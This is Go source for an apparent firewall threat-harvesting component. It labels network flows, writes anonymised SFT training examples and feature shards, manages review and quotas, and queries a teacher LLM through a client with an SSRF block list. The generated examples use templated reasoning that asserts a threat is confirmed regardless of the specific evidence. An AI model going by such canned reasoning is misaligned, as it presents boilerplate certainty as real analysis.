			oracles = append(oracles, "ebpf_dns_entropy")
			mitre = append(mitre, "T1071.004")
		}

		labelTier := "unlabeled_anomaly"
		score := 0.25
		if gold {
			labelTier = "gold_malicious"
			score = 0.98
		} else if silver {
			labelTier = "silver_malicious"
			score = 0.84
		} else if rec.firehose {
			labelTier = "benign_sampled"
			score = 0.05
			oracles = append(oracles, "firehose_capture")
		} else {
			// Stratified benign negative sampling check
			if cfg.BenignSampleRate <= 0 {
				continue
			}
			mod := int(math.Round(1.0 / cfg.BenignSampleRate))
			if mod < 1 {
				mod = 1
			}
			if (idx+int(rec.key.SrcPort)+int(rec.pktCount))%mod != 0 {
				continue
			}
			labelTier = "benign_sampled"
			score = 0.04
			oracles = append(oracles, "stratified_benign_negative")
		}

		ep := buildEpisodeFromFlow(rec, srcIP, dstIP, labelTier, score, oracles, mitre, cfg.PinGoldEpisodes)
		// Hunt S3-2: batch mode defers the O(episodes) index
		// rewrite and spool walk to once per flush; per-episode
		// rewrites made a spoofed-flow flood quadratic in IO.
		if err := m.recordEpisode(ep, true); err != nil {
			failed++
			if firstErr == nil {
				firstErr = err
			}
		} else {
			created++
		}
	}
	if created > 0 {
		m.mu.Lock()
		m.enforceSpoolQuotaLocked()
		if err := m.saveIndexLocked(); err != nil {
			log.Printf("[ThreatHarvester] FlushReadyFlows: saving spool index after batch failed: %v", err)
		}
		m.mu.Unlock()
	}
	if failed > 0 {
		m.recordFailures.Add(uint64(failed))
		log.Printf("[ThreatHarvester] FlushReadyFlows: %d of %d ready flows failed to record an episode (first error: %v); spool writes are failing, see Stats.RecordFailures", failed, len(ready), firstErr)
	}
	return created, failed
}

func protoNameFromNum(proto uint8) string {
	switch proto {
	case 6:
		return "TCP"
	case 17:
		return "UDP"
	case 1:
		return "ICMP"
	default:
		return fmt.Sprintf("PROTO_%d", proto)
	}
}

func formatSequencePreview(sizes []int16, iats []uint32) string {
	n := len(sizes)
	if n > 8 {
		n = 8
	}
	parts := make([]string, 0, n)
	for i := 0; i < n; i++ {
		if sizes[i] == 0 {
			continue
		}
		var iat uint32
		if i < len(iats) {
			iat = iats[i]
		}
		parts = append(parts, fmt.Sprintf("%+dB@%dus", sizes[i], iat))
	}
	return strings.Join(parts, ", ")
}

func buildEpisodeFromFlow(rec *pendingFlowRecord, srcIP, dstIP, labelTier string, score float64, oracles, mitre []string, pinGold bool) ThreatEpisode {
	// Hunt S3-14: the old ID was firstSeen-ms + 16-bit port XOR;
	// two flows in the same millisecond with the same XOR (both
	// attacker-controlled) collided and overwrote each other's
	// shards. The sequence suffix makes IDs unique per process.
	id := nextHarvesterEpisodeID(rec.firstSeen)
	pktSizes := rec.pktSizes[:]
	iats := rec.iatUs[:]
	durMs := rec.lastSeen.Sub(rec.firstSeen).Seconds() * 1000.0
	if durMs < 0.1 {
		durMs = 1.0
	}
	scrubbed, extraRed := ScrubThreatPayload(rec.payloadBuf.String())
	redactions := rec.redactions + extraRed

	var dsl strings.Builder
	fmt.Fprintf(&dsl, "[T+0.000s] WIRE_FLOW src=%s:%d -> dst=%s:%d proto=%s cookie=%d",
		srcIP, rec.key.SrcPort, dstIP, rec.key.DstPort, protoNameFromNum(rec.key.Proto), rec.socketCookie)
	if rec.ja4t != "" {
		fmt.Fprintf(&dsl, " ja4t=%s", rec.ja4t)
	}
	if rec.sni != "" {
		fmt.Fprintf(&dsl, " sni=%s", rec.sni)
	}
	if rec.dnsEntropy > 0 {
		fmt.Fprintf(&dsl, " dns_entropy=%.2f", rec.dnsEntropy)
	}
	dsl.WriteByte('\n')
	if seq := formatSequencePreview(pktSizes, iats); seq != "" {
		fmt.Fprintf(&dsl, "[T+0.004s] PKT_SEQ[%s] pkts=%d bytes=%d\n", seq, rec.pktCount, rec.byteCount)
	}
	if rec.procComm != "" || rec.cgroupID != 0 {
		fmt.Fprintf(&dsl, "[T+0.012s] HOST_PROC comm=%q pid=%d cgroup_id=%d memfd=%v\n",
			rec.procComm, rec.procPid, rec.cgroupID, rec.memfdExec)
	}
	if scrubbed != "" {
		preview := scrubbed
		if len(preview) > 512 {
			preview = preview[:512] + "..."
		}
		fmt.Fprintf(&dsl, "[T+0.025s] L7_SCRUBBED(%d_redactions) %q\n", redactions, preview)
	}
	if len(oracles) > 0 {
		fmt.Fprintf(&dsl, "[T+0.045s] ORACLE_VERDICT tier=%s score=%.2f sources=[%s]\n",
			labelTier, score, strings.Join(oracles, ","))
	}

	toolCall := ""
	reasoning := ""
	if labelTier == "gold_malicious" || labelTier == "silver_malicious" {
		mitreTag := "T1190"
		if len(mitre) > 0 {
			mitreTag = mitre[0]
		}
		// Never recommend blackholing an internal, protected, or
		// known-resolver address (the DNS-response source is the
		// resolver itself); sinkhole the exfil domain or defer to
		// the operator instead.
		toolCall = harvesterRecommendedTool(rec, srcIP, mitreTag, oracles)
		reasoning = fmt.Sprintf("Flow from %s targeting %s:%d triggered %s (%s). Coordinated wire timing + host lineage confirms threat posture; recommend TTL-bounded containment via the recommended tool.",
			srcIP, dstIP, rec.key.DstPort, strings.Join(oracles, " + "), mitreTag)
	} else {
		toolCall = "none (benign baseline verified)"
		reasoning = "Normal protocol handshake and benign packet inter-arrival distribution with zero honeypot, LSM, or IDS oracle triggers."
	}

	reviewStatus := "pending"
	pinned := false
	if labelTier == "gold_malicious" && pinGold {
		pinned = true
		reviewStatus = "pinned_gold"
	}

	return ThreatEpisode{
		ID:                 id,
		CreatedAt:          rec.firstSeen.Format(time.RFC3339),
		TimestampUnixMs:    rec.firstSeen.UnixMilli(),
		LabelTier:          labelTier,
		ReviewStatus:       reviewStatus,
		Pinned:             pinned,
		VerdictScore:       score,
		OracleSources:      oracles,
		MitreAttack:        mitre,
		SrcIP:              srcIP,
		DstIP:              dstIP,
		SrcPort:            rec.key.SrcPort,
		DstPort:            rec.key.DstPort,
		Proto:              rec.key.Proto,
		ProtoName:          protoNameFromNum(rec.key.Proto),
		PktCount:           rec.pktCount,
		ByteCount:          rec.byteCount,
		DurationMs:         durMs,
		DnsEntropy:         rec.dnsEntropy,
		JA4T:               rec.ja4t,
		SNI:                rec.sni,
		CgroupID:           rec.cgroupID,
		ProcComm:           rec.procComm,
		ProcPid:            rec.procPid,
		MemfdExec:          rec.memfdExec,
		RedactionCount:     redactions,
		PktSizes:           pktSizes,
		IatUs:              iats,
		ScrubbedPayload:    scrubbed,
		CausalDsl:          strings.TrimSpace(dsl.String()),
		ReasoningTrace:     reasoning,
		RecommendedMcpTool: toolCall,
	}
}

func (m *ThreatHarvesterManager) readRecentSuricataAlerts() map[string]string {
	alerts := make(map[string]string)
	evePath := "/var/log/suricata/eve.json"
	if m.vigilanteMgr != nil && m.vigilanteMgr.telemetryLog != "" {
		evePath = m.vigilanteMgr.telemetryLog
	}
	f, err := os.Open(evePath)
	if err != nil {
		return alerts
	}
	defer f.Close()
	fi, err := f.Stat()
	if err == nil {
		curOffset := m.eveOffset.Load()
		if curOffset > fi.Size() {
			curOffset = 0
		}
		if curOffset == 0 && fi.Size() > 256*1024 {
			curOffset = fi.Size() - 256*1024
		}
		if _, err := f.Seek(curOffset, io.SeekStart); err == nil {
			sc := bufio.NewScanner(f)
			for sc.Scan() {
				var row struct {
					EventType string `json:"event_type"`
					SrcIP     string `json:"src_ip"`
					Alert     struct {
						SignatureID int `json:"signature_id"`
					} `json:"alert"`
				}
				if err := json.Unmarshal(sc.Bytes(), &row); err == nil && row.EventType == "alert" && row.SrcIP != "" {
					alerts[row.SrcIP] = strconv.Itoa(row.Alert.SignatureID)
				}
			}
			if pos, err := f.Seek(0, io.SeekCurrent); err == nil {
				m.eveOffset.Store(pos)
			}
		}
	}
	return alerts
}

// RecordEpisode scrubs, writes compressed SFT JSONL + Parquet feature shards to disk,
// appends to index, and enforces spool quota while preserving pinned Gold episodes.
func (m *ThreatHarvesterManager) RecordEpisode(ep ThreatEpisode) error {
	return m.recordEpisode(ep, false)
}

// recordEpisode is RecordEpisode with an optional batch mode that
// defers quota enforcement and the index rewrite to the caller
// (FlushReadyFlows), so a flush of N flows pays them once, not N
// times (Hunt S3-2).
func (m *ThreatHarvesterManager) recordEpisode(ep ThreatEpisode, batch bool) error {
	// Ensure always-on redaction before writing a single byte to disk
	if ep.ScrubbedPayload != "" {
		cleaned, n := ScrubThreatPayload(ep.ScrubbedPayload)
		ep.ScrubbedPayload = cleaned
		ep.RedactionCount += n
	}
	if ep.CausalDsl != "" {
		cleanedDsl, n := ScrubThreatPayload(ep.CausalDsl)
		ep.CausalDsl = cleanedDsl
		ep.RedactionCount += n
	}
	if ep.ID == "" {
		ep.ID = nextHarvesterEpisodeID(time.Now().UTC())
	} else if !validThreatEpisodeID(ep.ID) {
		// Hunt S3-15: never let a caller-supplied ID reach shard
		// paths unchecked.
		return fmt.Errorf("invalid episode id %q", ep.ID)
	}
	if ep.CreatedAt == "" {
		ep.CreatedAt = time.Now().UTC().Format(time.RFC3339)
	}
	if ep.TimestampUnixMs == 0 {
		ep.TimestampUnixMs = time.Now().UTC().UnixMilli()
	}

	m.mu.Lock()
	defer m.mu.Unlock()

	// Hunt S3-14: a duplicate ID (e.g. two simulated episodes in
	// the same millisecond) must not overwrite the first one's
	// shards; mint a fresh ID instead.
	for _, existing := range m.episodes {
		if existing.ID == ep.ID {
			ep.ID = nextHarvesterEpisodeID(time.Now().UTC())
			break
		}
	}

	epDir := filepath.Join(m.cfg.SpoolDir, "episodes")
	if err := os.MkdirAll(epDir, 0750); err != nil {
		return err
	}

	if err := m.writeEpisodeShardLocked(&ep); err != nil {
		return err
	}
	m.episodes = append(m.episodes, ep)
	m.enforcePinnedCapLocked()
	if len(m.episodes) > maxInMemoryEpisodes {
		// Hunt S3-2: the total is a hard cap. Evict oldest
		// unpinned first, then oldest pinned — the old code
		// skipped pinned forever, so an all-pinned spool grew
		// without bound past the cap.
		over := len(m.episodes) - maxInMemoryEpisodes
		over -= m.evictOldestCountLocked(over, false)
		if over > 0 {
			m.evictOldestCountLocked(over, true)
		}
	}
	if batch {
		return nil
	}
	m.enforceSpoolQuotaLocked()
	return m.saveIndexLocked()
}

// enforcePinnedCapLocked bounds the pinned set (Hunt S3-2): when it
// exceeds maxPinnedEpisodes the oldest auto-pinned (pinned_gold)
// episodes are unpinned so quota/count eviction can reclaim them.
// Operator-reviewed pins (approved_malicious / marked_benign) are
// unpinned only if no auto-pinned episode remains.
func (m *ThreatHarvesterManager) enforcePinnedCapLocked() {
	pinned := 0
	for _, ep := range m.episodes {
		if ep.Pinned {
			pinned++
		}
	}
	for pinned > maxPinnedEpisodes {
		idx := -1
		for i, ep := range m.episodes {
			if ep.Pinned && ep.ReviewStatus == "pinned_gold" {
				idx = i
				break
			}
		}
		if idx < 0 {
			for i, ep := range m.episodes {
				if ep.Pinned {
					idx = i
					break
				}
			}
		}
		if idx < 0 {
			return
		}
		m.episodes[idx].Pinned = false
		if m.episodes[idx].ReviewStatus == "pinned_gold" {
			m.episodes[idx].ReviewStatus = "pending"
		}
		pinned--
	}
}

// evictOldestCountLocked removes up to toRemove oldest episodes.
// With allowPinned=false only unpinned episodes go; with true,
// pinned episodes are eligible too (the hard total cap, Hunt S3-2).
// Returns how many were removed.
func (m *ThreatHarvesterManager) evictOldestCountLocked(toRemove int, allowPinned bool) int {
	if toRemove <= 0 {
		return 0
	}
	kept := make([]ThreatEpisode, 0, len(m.episodes))
	removed := 0
	for _, ep := range m.episodes {
		if removed < toRemove && (allowPinned || !ep.Pinned) {
			// Hunt S3-15: only server-shaped IDs reach shard paths.
			if validThreatEpisodeID(ep.ID) {
				_ = os.Remove(m.episodeZstPathLocked(ep.ID))
				_ = os.Remove(m.episodeParquetPathLocked(ep.ID))
			}
			removed++
			continue
		}
		kept = append(kept, ep)
	}
	m.episodes = kept
	return removed
}

// EnforceSpoolQuota removes oldest unpinned episodes whenever SpoolDir exceeds
// configured quota while preserving Pinned (Gold / human-reviewed) episodes.
func (m *ThreatHarvesterManager) EnforceSpoolQuota() int {
	m.mu.Lock()
	defer m.mu.Unlock()
	evicted := m.enforceSpoolQuotaLocked()
	if evicted > 0 {
		_ = m.saveIndexLocked()
	}
	return evicted
}

func (m *ThreatHarvesterManager) enforceSpoolQuotaLocked() int {
	limit := m.quotaLimitBytesLocked()
	if limit <= 0 {
		return 0
	}
	used := m.computeSpoolBytesLocked()
	if used <= limit {
		return 0
	}

	evicted := 0
	kept := make([]ThreatEpisode, 0, len(m.episodes))
	for _, ep := range m.episodes {
		if used > limit && !ep.Pinned && validThreatEpisodeID(ep.ID) {
			zPath := m.episodeZstPathLocked(ep.ID)
			pPath := m.episodeParquetPathLocked(ep.ID)
			if st, err := os.Stat(zPath); err == nil {
				used -= st.Size()
			}
			if st, err := os.Stat(pPath); err == nil {
				used -= st.Size()
			}
			_ = os.Remove(zPath)
			_ = os.Remove(pPath)
			evicted++
			continue
		}
		kept = append(kept, ep)
	}
	m.episodes = kept
	return evicted
}

type SftChatMessage struct {
	Role    string `json:"role"`
	Content string `json:"content"`
}

type SftTrainingExample struct {
	ID              string           `json:"id"`
	LabelTier       string           `json:"label_tier"`
	ReviewStatus    string           `json:"review_status"`
	SrcSubnetPrefix string           `json:"src_subnet_prefix"`
	OracleSources   []string         `json:"oracle_sources"`
	MitreAttack     []string         `json:"mitre_attack"`
	Messages        []SftChatMessage `json:"messages"`
}

func extractSubnetPrefix(ipStr string) string {
	ip := net.ParseIP(ipStr)
	if ip == nil {
		return "0.0.0.0/0"
	}
	if v4 := ip.To4(); v4 != nil {
		return fmt.Sprintf("%d.%d.%d.0/24", v4[0], v4[1], v4[2])
	}
	v6 := ip.To16()
	var prefix [16]byte
	copy(prefix[:8], v6[:8])
	return net.IP(prefix[:]).String() + "/64"
}

func (m *ThreatHarvesterManager) writeEpisodeShardLocked(ep *ThreatEpisode) error {
	// Hunt S3-15: shard paths are built from the episode ID; refuse
	// anything that is not a server-generated shape.
	if !validThreatEpisodeID(ep.ID) {
		return fmt.Errorf("invalid episode id %q", ep.ID)
	}
	epDir := filepath.Join(m.cfg.SpoolDir, "episodes")
	if err := os.MkdirAll(epDir, 0750); err != nil {
		return err
	}

	// R5-B-L3: shards are written with the same Crypto-PAn
	// anonymizer as the export path (and the teacher-LLM path),
	// not anon=nil. The export regenerates from in-memory
	// episodes, so no reader depends on raw shards; nothing
	// reads shard bytes back at all. Fail closed if the
	// anonymizer cannot be built, like the export/teacher paths.
	anon, err := NewCryptoPanAnonymizer(m.cfg.AnonymizationSalt, filepath.Join(m.cfg.SpoolDir, ".anon_salt"))
	if err != nil {
		return fmt.Errorf("threat harvester anonymizer unavailable: %w", err)
	}

	sftRec := episodeToSftExample(*ep, anon)
	sftJSON, err := json.Marshal(sftRec)
	if err != nil {
		return err
	}
	var zstBuf bytes.Buffer
	zw, err := zstd.NewWriter(&zstBuf)
	if err != nil {
		return err
	}
	_, _ = zw.Write(append(sftJSON, '\n'))
	if err := zw.Close(); err != nil {
		return err
	}
	if err := os.WriteFile(m.episodeZstPathLocked(ep.ID), zstBuf.Bytes(), 0640); err != nil {
		return err
	}

	var pqBuf bytes.Buffer
	row := episodeToParquetRow(*ep, anon)
	if err := WriteThreatFeatureParquet(&pqBuf, []ThreatParquetRow{row}); err != nil {
		return err
	}
	if err := os.WriteFile(m.episodeParquetPathLocked(ep.ID), pqBuf.Bytes(), 0640); err != nil {
		return err
	}

	ep.SpoolBytes = int64(zstBuf.Len() + pqBuf.Len())
	return nil
}

func episodeToSftExample(ep ThreatEpisode, anon *CryptoPanAnonymizer) SftTrainingExample {
	srcIP := ep.SrcIP
	dstIP := ep.DstIP
	sni := ep.SNI
	dsl := ep.CausalDsl
	tool := ep.RecommendedMcpTool
	reasoning := ep.ReasoningTrace
	if anon != nil {
		srcIP = anon.AnonymizeIP(srcIP)
		dstIP = anon.AnonymizeIP(dstIP)
		if sni != "" {
			rawSni := sni
			sni = anon.AnonymizeHostname(rawSni)
			dsl = strings.ReplaceAll(dsl, rawSni, sni)
			tool = strings.ReplaceAll(tool, rawSni, sni)
			reasoning = strings.ReplaceAll(reasoning, rawSni, sni)
		}
		dsl = anon.AnonymizeText(dsl)
		tool = anon.AnonymizeText(tool)
		reasoning = anon.AnonymizeText(reasoning)
	}
	assistant := fmt.Sprintf("<thinking>\n%s\n</thinking>\n\n<verdict>%s</verdict>\n<mitre>%s</mitre>\n<recommended_mcp_tool>%s</recommended_mcp_tool>",
		reasoning, ep.LabelTier, strings.Join(ep.MitreAttack, ","), tool)

	userContent := fmt.Sprintf("Analyze EluvixOS Blackbox Telemetry Episode `%s` (%s:%d -> %s:%d, %s):\n\n%s",
		ep.ID, srcIP, ep.SrcPort, dstIP, ep.DstPort, ep.ProtoName, dsl)

	return SftTrainingExample{
		ID:              ep.ID,
		LabelTier:       ep.LabelTier,
		ReviewStatus:    ep.ReviewStatus,
		SrcSubnetPrefix: extractSubnetPrefix(srcIP),
		OracleSources:   ep.OracleSources,
		MitreAttack:     ep.MitreAttack,
		Messages: []SftChatMessage{
			{Role: "system", Content: harvesterDefaultSftSystem},
			{Role: "user", Content: userContent},
			{Role: "assistant", Content: assistant},
		},
	}
}

func episodeToParquetRow(ep ThreatEpisode, anon *CryptoPanAnonymizer) ThreatParquetRow {
	srcIP := ep.SrcIP
	dstIP := ep.DstIP
	sni := ep.SNI
	if anon != nil {
		srcIP = anon.AnonymizeIP(srcIP)
		dstIP = anon.AnonymizeIP(dstIP)
		if sni != "" {
			sni = anon.AnonymizeHostname(sni)
		}
	}
	return ThreatParquetRow{
		EpisodeID:       ep.ID,
		TimestampUnixMs: ep.TimestampUnixMs,
		SrcIP:           srcIP,
		DstIP:           dstIP,
		SrcPort:         int32(ep.SrcPort),
		DstPort:         int32(ep.DstPort),
		Proto:           int32(ep.Proto),
		PktCount:        int64(ep.PktCount),
		ByteCount:       int64(ep.ByteCount),
		DurationMs:      ep.DurationMs,
		DnsEntropy:      ep.DnsEntropy,
		JA4T:            ep.JA4T,
		SNI:             sni,
		PktSizes:        ep.PktSizes,
		IatUs:           ep.IatUs,
		LabelTier:       ep.LabelTier,
	}
}

func (m *ThreatHarvesterManager) ListEpisodes(tier, reviewStatus string, limit int) []ThreatEpisode {
	m.mu.RLock()
	defer m.mu.RUnlock()

	if limit <= 0 {
		limit = 100
	}
	out := make([]ThreatEpisode, 0, len(m.episodes))
	for i := len(m.episodes) - 1; i >= 0; i-- {
		ep := m.episodes[i]
		if tier != "" && tier != "all" && ep.LabelTier != tier {
			continue
		}
		if reviewStatus != "" && reviewStatus != "all" && ep.ReviewStatus != reviewStatus {
			continue
		}
		out = append(out, ep)
		if len(out) >= limit {
			break
		}
	}
	return out
}

func (m *ThreatHarvesterManager) ReviewEpisode(id, action string) (*ThreatEpisode, error) {
	// R4-A-L1: the id flows into shard paths (and os.Remove on the
	// delete action); reject anything that is not a server-generated
	// episode id before it ever reaches filepath.Join.
	if !validThreatEpisodeID(id) {
		return nil, fmt.Errorf("invalid episode id %q", id)
	}
	m.mu.Lock()
	defer m.mu.Unlock()

	for i := range m.episodes {
		if m.episodes[i].ID != id {
			continue
		}
		switch action {
		case "delete":
			_ = os.Remove(m.episodeZstPathLocked(id))
			_ = os.Remove(m.episodeParquetPathLocked(id))
			deleted := m.episodes[i]
			m.episodes = append(m.episodes[:i], m.episodes[i+1:]...)
			_ = m.saveIndexLocked()
			return &deleted, nil
		case "pinned_gold":
			m.episodes[i].Pinned = true
			m.episodes[i].LabelTier = "gold_malicious"
			m.episodes[i].ReviewStatus = "pinned_gold"
			m.episodes[i].VerdictScore = 1.0
		case "approved_malicious":
			m.episodes[i].Pinned = true
			m.episodes[i].ReviewStatus = "approved_malicious"
		case "marked_benign":
			m.episodes[i].Pinned = true
			m.episodes[i].LabelTier = "benign_sampled"
			m.episodes[i].ReviewStatus = "marked_benign"
			m.episodes[i].VerdictScore = 0.0
			m.episodes[i].RecommendedMcpTool = "none (operator marked benign false-positive)"
		default:
			return nil, fmt.Errorf("unsupported review action: %s", action)
		}
		_ = m.writeEpisodeShardLocked(&m.episodes[i])
		_ = m.saveIndexLocked()
		cp := m.episodes[i]
		return &cp, nil
	}
	return nil, fmt.Errorf("episode %s not found", id)
}

var (
	harvesterBlockedV4CIDRs []*net.IPNet
	harvesterBlockedV6CIDRs []*net.IPNet
)

func init() {
	for _, cidr := range []string{
		"0.0.0.0/8",
		"169.254.0.0/16",
	} {
		if _, ipNet, err := net.ParseCIDR(cidr); err == nil {
			harvesterBlockedV4CIDRs = append(harvesterBlockedV4CIDRs, ipNet)
		}
	}
	for _, cidr := range []string{
		"::/128",
		"fe80::/10",
		"fec0::/10",
		"100::/64",
		"2001:db8::/32",
		"2001::/32",
		"2002::/16",
		"64:ff9b:1::/48",
	} {
		if _, ipNet, err := net.ParseCIDR(cidr); err == nil {
			harvesterBlockedV6CIDRs = append(harvesterBlockedV6CIDRs, ipNet)
		}
	}
}

func isExplicitLoopbackHost(host string) bool {
	trimmed := strings.TrimSpace(host)
	if trimmed == "" {
		return false
	}
	if strings.EqualFold(trimmed, "localhost") {
		return true
	}
	if ip := net.ParseIP(trimmed); ip != nil {
		return ip.IsLoopback()
	}
	return false
}

func isBlockedHarvesterSSRFIP(ip net.IP, allowLoopback bool) bool {
	if ip == nil {
		return true
	}
	if ip.IsUnspecified() || ip.IsMulticast() || ip.IsLinkLocalUnicast() || ip.IsLinkLocalMulticast() {
		return true
	}
	if ip.IsLoopback() {
		return !allowLoopback
	}
	if v4 := ip.To4(); v4 != nil {
		for _, cidr := range harvesterBlockedV4CIDRs {
			if cidr.Contains(v4) {
				return true
			}
		}
		return false
	}
	for _, cidr := range harvesterBlockedV6CIDRs {
		if cidr.Contains(ip) {
			return true
		}
	}
	return false
}

// newHarvesterSafeHTTPClient constructs an HTTP client for outbound harvester
// integrations that rejects redirects and enforces post-DNS IP filtering
// against link-local/IMDS, unspecified, and (unless opted in) loopback targets.
func newHarvesterSafeHTTPClient(timeout time.Duration, allowLoopback bool) *http.Client {
	dialer := &net.Dialer{
		Timeout:   10 * time.Second,
		KeepAlive: 30 * time.Second,
	}
	transport := &http.Transport{
		Proxy: nil,
		DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
			host, port, err := net.SplitHostPort(addr)
			if err != nil {
				return nil, fmt.Errorf("invalid outbound address %q: %w", addr, err)
			}
			var ips []net.IP
			if parsed := net.ParseIP(host); parsed != nil {
				ips = []net.IP{parsed}
			} else {
				resolved, err := net.DefaultResolver.LookupIPAddr(ctx, host)
				if err != nil {
					return nil, fmt.Errorf("resolve %q: %w", host, err)
				}
				for _, r := range resolved {
					ips = append(ips, r.IP)
				}
			}
			if len(ips) == 0 {
				return nil, fmt.Errorf("no IP addresses resolved for %q", host)
			}
			for _, ip := range ips {
				if isBlockedHarvesterSSRFIP(ip, allowLoopback) {
					return nil, fmt.Errorf("blocked SSRF target IP %s for host %q", ip.String(), host)
				}
			}
			var lastErr error
			for _, ip := range ips {
				conn, err := dialer.DialContext(ctx, network, net.JoinHostPort(ip.String(), port))
				if err == nil {
					return conn, nil
				}
				lastErr = err
			}
			return nil, lastErr
		},
	}
	return &http.Client{
		Timeout:   timeout,
		Transport: transport,
		CheckRedirect: func(_ *http.Request, _ []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
}

// AnnotateEpisodeWithTeacherLLM calls an OpenAI-compatible Teacher-LLM endpoint
// with strict hourly call-budget enforcement to refine Silver/ambiguous reasoning.
//
// R4-A-M7: the prompt is anonymized with the same Crypto-PAn anonymizer
// as the export path before anything leaves the box, unless the
// operator explicitly opted in to raw telemetry
// (TeacherLlm.AllowRawTelemetry) for a local/trusted teacher. The
// recommended MCP tool from the reply is only stored, never executed.
func (m *ThreatHarvesterManager) AnnotateEpisodeWithTeacherLLM(ctx context.Context, id string) (*ThreatEpisode, error) {
	m.mu.RLock()
	fullCfg := m.cfg
	cfg := m.cfg.TeacherLlm
	var target *ThreatEpisode
	for i := range m.episodes {
		if m.episodes[i].ID == id {
			cp := m.episodes[i]
			target = &cp
			break
		}
	}
	m.mu.RUnlock()

	if target == nil {
		return nil, fmt.Errorf("episode %s not found", id)
	}
	if !cfg.Enabled || strings.TrimSpace(cfg.Endpoint) == "" {
		return nil, fmt.Errorf("teacher LLM annotator is disabled in configuration")
	}
	parsedEndpoint, err := url.Parse(strings.TrimSpace(cfg.Endpoint))
	if err != nil || (parsedEndpoint.Scheme != "http" && parsedEndpoint.Scheme != "https") || parsedEndpoint.Host == "" {
		return nil, fmt.Errorf("invalid teacher LLM endpoint URL %q", cfg.Endpoint)
	}
	allowLoopback := cfg.AllowLoopback || isExplicitLoopbackHost(parsedEndpoint.Hostname())

	// R4-A-M7: anonymize IPs, SNI, and the Causal DSL before building
	// the teacher prompt. Fail closed if the anonymizer cannot be
	// built — shipping raw telemetry because anonymization errored
	// would silently defeat the control.
	promptSrcIP, promptDstIP, promptDsl := target.SrcIP, target.DstIP, target.CausalDsl
	if !cfg.AllowRawTelemetry {
		anon, err := NewCryptoPanAnonymizer(fullCfg.AnonymizationSalt, filepath.Join(fullCfg.SpoolDir, ".anon_salt"))
		if err != nil {
			return nil, fmt.Errorf("teacher LLM anonymizer unavailable: %w", err)
		}
		promptSrcIP = anon.AnonymizeIP(target.SrcIP)
		promptDstIP = anon.AnonymizeIP(target.DstIP)
		if target.SNI != "" {
			promptDsl = strings.ReplaceAll(promptDsl, target.SNI, anon.AnonymizeHostname(target.SNI))
		}
		promptDsl = anon.AnonymizeText(promptDsl)
	}

	m.teacherMu.Lock()
	now := time.Now().UTC()
	cutoff := now.Add(-1 * time.Hour)
	kept := m.teacherCallHist[:0]
	for _, ts := range m.teacherCallHist {
		if ts.After(cutoff) {
			kept = append(kept, ts)
		}
	}
	m.teacherCallHist = kept
	maxCalls := cfg.MaxCallsPerHour
	if maxCalls <= 0 {
		maxCalls = 30
	}
	if len(m.teacherCallHist) >= maxCalls {
		m.teacherMu.Unlock()
		return nil, fmt.Errorf("teacher LLM hourly budget exceeded (%d/%d calls in last 1h)", len(m.teacherCallHist), maxCalls)
	}
	m.teacherCallHist = append(m.teacherCallHist, now)
	m.teacherMu.Unlock()

	reqBody, _ := json.Marshal(map[string]any{
		"model": cfg.Model,
		"messages": []map[string]string{
			{
				"role":    "system",
				"content": "You are a senior SOC Threat Researcher writing concise gold-standard reasoning traces and MITRE ATT&CK tags for NGFW training datasets. Respond in JSON with keys: reasoningTrace, mitreAttack (array of strings), recommendedMcpTool.",
			},
			{
				"role":    "user",
				"content": fmt.Sprintf("Episode %s (%s -> %s:%d):\n%s", target.ID, promptSrcIP, promptDstIP, target.DstPort, promptDsl),
			},
		},
		"temperature": 0.1,
	})

	req, err := http.NewRequestWithContext(ctx, http.MethodPost, parsedEndpoint.String(), bytes.NewReader(reqBody))
	if err != nil {
		return nil, err
	}
	req.Header.Set("Content-Type", "application/json")
	if cfg.ApiKey != "" {
		req.Header.Set("Authorization", "Bearer "+cfg.ApiKey)
	}

	client := newHarvesterSafeHTTPClient(30*time.Second, allowLoopback)
	resp, err := client.Do(req)
	if err != nil {
		return nil, fmt.Errorf("teacher LLM request failed: %w", err)
	}
	defer resp.Body.Close()
	if resp.StatusCode >= 300 {
		errBytes, _ := io.ReadAll(io.LimitReader(resp.Body, 4096))
		return nil, fmt.Errorf("teacher LLM returned HTTP %d: %s", resp.StatusCode, strings.TrimSpace(string(errBytes)))
	}

	var parsed struct {
		Choices []struct {
			Message struct {
				Content string `json:"content"`
			} `json:"message"`
		} `json:"choices"`
	}
	if err := json.NewDecoder(io.LimitReader(resp.Body, 256*1024)).Decode(&parsed); err != nil {
		return nil, err
	}
	if len(parsed.Choices) == 0 {
		return nil, fmt.Errorf("teacher LLM returned zero completion choices")
	}

	content := strings.TrimSpace(parsed.Choices[0].Message.Content)
	var llmOut struct {
		ReasoningTrace     string   `json:"reasoningTrace"`
		MitreAttack        []string `json:"mitreAttack"`
		RecommendedMcpTool string   `json:"recommendedMcpTool"`
	}
	if err := json.Unmarshal([]byte(content), &llmOut); err != nil {
		llmOut.ReasoningTrace = content
	}

	m.mu.Lock()
	defer m.mu.Unlock()
	for i := range m.episodes {
		if m.episodes[i].ID == id {
			if llmOut.ReasoningTrace != "" {
				m.episodes[i].ReasoningTrace = llmOut.ReasoningTrace
			}
			if len(llmOut.MitreAttack) > 0 {
				m.episodes[i].MitreAttack = llmOut.MitreAttack
			}
			if llmOut.RecommendedMcpTool != "" {
				m.episodes[i].RecommendedMcpTool = sanitizeRecommendedMcpTool(llmOut.RecommendedMcpTool)
			}
			m.episodes[i].OracleSources = appendIfMissing(m.episodes[i].OracleSources, "teacher_llm")
			_ = m.writeEpisodeShardLocked(&m.episodes[i])
			_ = m.saveIndexLocked()
			cp := m.episodes[i]
			return &cp, nil
		}
	}
	return nil, fmt.Errorf("episode %s vanished before update", id)
}

func appendIfMissing(slice []string, item string) []string {
	for _, s := range slice {
		if s == item {
			return slice
		}
	}
	return append(slice, item)
}

// ExportCorpusTarZst packages all harvested episodes into a dual-track dataset archive
// (.tar.zst) containing manifest.json, train.jsonl, val.jsonl, and features.parquet.
func (m *ThreatHarvesterManager) ExportCorpusTarZst(w io.Writer, anonymize bool) error {
	m.mu.RLock()
	cfg := m.cfg
	eps := make([]ThreatEpisode, len(m.episodes))
	copy(eps, m.episodes)
	m.mu.RUnlock()

	var anon *CryptoPanAnonymizer
	if anonymize {
		var err error
		anon, err = NewCryptoPanAnonymizer(cfg.AnonymizationSalt, filepath.Join(cfg.SpoolDir, ".anon_salt"))
		if err != nil {
			return err
		}
	}

	// R4-A-M5: simulated episodes never enter the exported training
	// corpus — they are pipeline test data, not labelled ground
	// truth. (ShipCorpusToS3 funnels through here, so it inherits
